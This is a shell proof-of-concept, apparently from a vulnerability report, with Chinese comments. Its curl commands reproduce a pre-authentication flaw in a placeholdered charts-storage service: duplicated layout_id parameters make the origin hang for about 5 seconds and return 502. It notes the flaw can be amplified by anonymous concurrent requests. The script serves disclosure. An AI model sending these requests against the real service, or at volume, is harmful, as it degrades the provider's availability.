# ============================================================
# 前置
# - 匿名可达 charts-storage.<brand>.com；无需账号 / Cookie / JWT
# - 必须直连：curl --noproxy '*'（本机 mitmproxy 对该域 TLS 握手失败，走代理=假阴性）
# - 带 Origin: https://www.<brand>.com（命中 CORS 处理链，复现稳定）
# - 路径段在归档材料中被术语替换（形似 drawings 的布局子资源路由），
#   复现前先用一次正常请求从响应/抓包核对真实路径，勿照抄占位符
# ============================================================
H='https://charts-storage.<brand>.com'
LID='abcdefgh'            # 任意 8 位 layout id，无需真实存在
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
ORIGIN='https://www.<brand>.com'

# 0) 基线：单 layout_id 走正常鉴权分支，快速 403（对照）
curl -skS --noproxy '*' -A "$UA" -H "Origin: $ORIGIN" \
  -w '\n>> %{http_code} %{time_total}s\n' \
  "$H/charts-storage/layout/$LID/<layout-subroute>?chart_id=1&layout_id=$LID"
# 期望：403  0.1~0.3s  {"errorMsg":"JWT validation failed"}

# 1) 重复 layout_id（两个及以上）→ 502 + 约 5s
curl -skS --noproxy '*' -A "$UA" -H "Origin: $ORIGIN" -o /dev/null \
  -w '>> %{http_code} %{time_total}s\n' \
  "$H/charts-storage/layout/$LID/<layout-subroute>?chart_id=1&jwt=x&layout_id=$LID&layout_id=1"
# 期望：502  5.0~5.2s（nginx 502 Bad Gateway 页，server: tv，无 x-perm-error）

# 2) 去掉 jwt，仍 502 → 证明缺陷发生在 JWT 鉴权之前
curl -skS --noproxy '*' -A "$UA" -H "Origin: $ORIGIN" -o /dev/null \
  -w '>> %{http_code} %{time_total}s\n' \
  "$H/charts-storage/layout/$LID/<layout-subroute>?chart_id=1&layout_id=$LID&layout_id=1"

# 3) 换同一 layout 前缀下的其它子路由（sizes / subscribe）→ 同样 502
#    证明是服务级参数处理问题，而非单端点偶发
for sub in sizes subscribe; do
  curl -skS --noproxy '*' -A "$UA" -H "Origin: $ORIGIN" -o /dev/null \
    -w "$sub >> %{http_code} %{time_total}s\n" \
    "$H/charts-storage/layout/$LID/$sub?jwt=x&layout_id=$LID&layout_id=1"
done

# ------------------------------------------------------------
# 阴性对照（防止把别的 502 现象误判成本条）
#   - 重复 chart_id / symbol / jwt 单参数：不触发
#   - 单 layout_id + 假 jwt：只回 403（不进故障分支）
#   - 事后打 /charts-storage/：仍 404 存活 ⇒ 单请求级故障，不是持续宕机
#
# 常见失败原因
#   1) 走了代理 / CDN 分流：TLS 失败或早退 4xx-5xx，看不到 5s 挂起
#   2) 路径段抄错：直接落 404，压根没到 handler
#   3) 只发了一个 layout_id：正常走鉴权，回 403
#   4) 缺 Origin 头：部分链路走不同 CORS 分支，复现不一致
#   5) 并发放大时上游限流已触发，502 可能来自前置层而非本条缺陷
# ------------------------------------------------------------
# 影响面定位：低危可用性缺陷。可匿名并发放大，单请求级 ~5s 占用源站处理资源，
# 不涉及数据读取/写入/越权；不要把它写成会话劫持或 RCE。